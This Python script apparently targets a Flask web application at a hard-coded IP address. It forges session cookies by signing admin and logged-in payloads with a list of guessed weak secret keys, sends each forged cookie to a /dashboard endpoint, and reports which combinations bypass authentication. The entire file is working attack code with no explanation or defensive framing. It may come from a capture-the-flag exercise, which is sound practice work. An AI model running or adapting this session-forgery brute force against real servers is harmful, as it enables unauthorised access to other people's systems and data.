import requests
from flask.sessions import SecureCookieSessionInterface

BASE = "http://23.179.17.92:5000"

secrets = [
    "secret",
    "SECRET_KEY",
    "secret_key",
    "dev",
    "development",
    "flask",
    "securevault",
    "secure_vault",
    "vault",
    "internal",
    "changeme",
    "password",
    "admin",
    "test",
    "default",
    "campaigncity",
    "campaign_city",
    "campaign",
]

payloads = [
    {"logged_in": True},
    {"authenticated": True},
    {"is_admin": True},
    {"is_authenticated": True},
    {"username": "admin"},
    {"user": "admin"},
    {"role": "admin"},
    {"logged_in": True, "username": "admin"},
    {"authenticated": True, "username": "admin"},
    {"is_admin": True, "username": "admin"},
    {"user_id": 1, "username": "admin"},
    {"uid": "admin", "role": "admin"},
]


class DummyApp:
    def __init__(self, secret: str):
        self.secret_key = secret
        self.config = {"SECRET_KEY_FALLBACKS": []}


def make_cookie(secret: str, payload: dict) -> str:
    serializer = SecureCookieSessionInterface().get_signing_serializer(DummyApp(secret))
    return serializer.dumps(payload)


def main() -> None:
    s = requests.Session()
    hits = []
    for secret in secrets:
        for payload in payloads:
            try:
                cookie = make_cookie(secret, payload)
                r = s.get(f"{BASE}/dashboard", cookies={"session": cookie}, allow_redirects=False, timeout=8)
                if r.status_code == 200:
                    print("HIT", secret, payload)
                    hits.append((secret, payload, r.text[:120]))
            except Exception:
                continue

    print("TOTAL_HITS", len(hits))
    for secret, payload, body in hits:
        print("SECRET:", secret)
        print("PAYLOAD:", payload)
        print("BODY:", body)


if __name__ == "__main__":
    main()
